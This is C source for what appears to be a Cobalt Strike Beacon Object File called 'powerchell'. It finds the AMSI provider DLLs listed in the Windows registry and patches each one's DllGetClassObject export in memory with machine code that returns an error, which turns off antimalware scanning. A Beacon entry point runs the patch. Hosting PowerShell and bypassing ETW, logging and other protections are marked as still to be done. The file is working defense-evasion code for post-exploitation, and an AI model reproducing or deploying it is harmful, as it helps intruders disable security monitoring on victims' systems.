#include "powerchell.h"

// Provider patch approach per research/amsi-provider-patch-eat-hook-reference.md
// Enumerate HKLM\\SOFTWARE\\Microsoft\\AMSI\\Providers CLSIDs,
// resolve each provider DLL via HKLM\\SOFTWARE\\Classes\\CLSID\\{CLSID}\\InprocServer32,
// then patch export DllGetClassObject to immediately return E_INVALIDARG.

static BOOL PatchOneProviderDll(LPCWSTR dllPath)
{
    HMODULE hMod = KERNEL32$GetModuleHandleW(dllPath);
    if (!hMod)
        hMod = KERNEL32$LoadLibraryW(dllPath);

    if (!hMod)
        return FALSE;

    void* p = (void*)KERNEL32$GetProcAddress(hMod, "DllGetClassObject");
    if (!p)
        return FALSE;

#ifdef _M_AMD64
    // mov eax, 0x80070057 ; ret
    unsigned char patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    SIZE_T patchLen = sizeof(patch);
#else
    // x86: mov eax,0x80070057 ; ret 0x18
    unsigned char patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC2, 0x18, 0x00 };
    SIZE_T patchLen = sizeof(patch);
#endif

    DWORD oldProt = 0;
    if (!KERNEL32$VirtualProtect(p, patchLen, PAGE_EXECUTE_READWRITE, &oldProt))
        return FALSE;

    MSVCRT$memcpy(p, patch, patchLen);

    DWORD tmp = 0;
    KERNEL32$VirtualProtect(p, patchLen, oldProt, &tmp);

    return TRUE;
}

BOOL PatchAmsiProviders(void)
{
    HKEY hProviders = NULL;
    LSTATUS st;

    st = ADVAPI32$RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\AMSI\\Providers",
        0,
        KEY_READ,
        &hProviders);

    if (st != ERROR_SUCCESS)
        return FALSE;

    BOOL anyPatched = FALSE;

    // Enumerate CLSID subkeys
    for (DWORD i = 0;; i++)
    {
        WCHAR clsid[128];
        DWORD clsidLen = ARRAYSIZE(clsid);

        st = ADVAPI32$RegEnumKeyExW(hProviders, i, clsid, &clsidLen, NULL, NULL, NULL, NULL);
        if (st == ERROR_NO_MORE_ITEMS)
            break;
        if (st != ERROR_SUCCESS)
            continue;

        // Build InprocServer32 key path: SOFTWARE\Classes\CLSID\<CLSID>\InprocServer32
        WCHAR subkey[256];
        MSVCRT$memset(subkey, 0, sizeof(subkey));

        KERNEL32$lstrcpyW(subkey, L"SOFTWARE\\Classes\\CLSID\\");
        KERNEL32$lstrcatW(subkey, clsid);
        KERNEL32$lstrcatW(subkey, L"\\InprocServer32");

        HKEY hInproc = NULL;
        st = ADVAPI32$RegOpenKeyExW(HKEY_LOCAL_MACHINE, subkey, 0, KEY_READ, &hInproc);
        if (st != ERROR_SUCCESS)
            continue;

        // Query default value (dll path)
        DWORD type = 0;
        DWORD cb = 0;
        st = ADVAPI32$RegQueryValueExW(hInproc, NULL, NULL, &type, NULL, &cb);
        if (st != ERROR_SUCCESS || cb == 0 || (type != REG_SZ && type != REG_EXPAND_SZ))
        {
            ADVAPI32$RegCloseKey(hInproc);
            continue;
        }

        WCHAR* path = (WCHAR*)MSVCRT$malloc(cb + sizeof(WCHAR));
        if (!path)
        {
            ADVAPI32$RegCloseKey(hInproc);
            continue;
        }
        MSVCRT$memset(path, 0, cb + sizeof(WCHAR));

        st = ADVAPI32$RegQueryValueExW(hInproc, NULL, NULL, &type, (LPBYTE)path, &cb);
        ADVAPI32$RegCloseKey(hInproc);

        if (st == ERROR_SUCCESS)
        {
            if (PatchOneProviderDll(path))
                anyPatched = TRUE;
        }

        MSVCRT$free(path);
    }

    ADVAPI32$RegCloseKey(hProviders);
    return anyPatched;
}

void go(char* buffer, unsigned long length)
{
    datap parser;
    BeaconDataParse(&parser, buffer, length);

    // Expected args: mode ("-c" or "-interactive"), then command string (optional)
    char* mode = BeaconDataExtract(&parser, NULL);
    char* cmd  = BeaconDataExtract(&parser, NULL);

    if (!mode)
    {
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] Missing mode argument");
        return;
    }

    BOOL amsiOk = PatchAmsiProviders();
    BeaconPrintf(CALLBACK_OUTPUT, "[powerchell] AMSI provider patch: %s", amsiOk ? "OK" : "FAILED/NO-PROVIDERS");

    if (MSVCRT$strcmp(mode, "-interactive") == 0)
    {
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] interactive mode not yet implemented in this initial port");
        return;
    }

    if (MSVCRT$strcmp(mode, "-c") == 0)
    {
        if (!cmd || MSVCRT$strlen(cmd) == 0)
        {
            BeaconPrintf(CALLBACK_ERROR, "[powerchell] -c requires a command string");
            return;
        }

        BeaconPrintf(CALLBACK_OUTPUT, "[powerchell] TODO: host CLR + run PowerShell script: %s", cmd);
        BeaconPrintf(CALLBACK_OUTPUT, "[powerchell] NOTE: only AMSI provider patch implemented so far; runspace hosting/ETW/logging/CLM/EP bypass pending.");
        return;
    }

    BeaconPrintf(CALLBACK_ERROR, "[powerchell] Unknown mode: %s", mode);
}
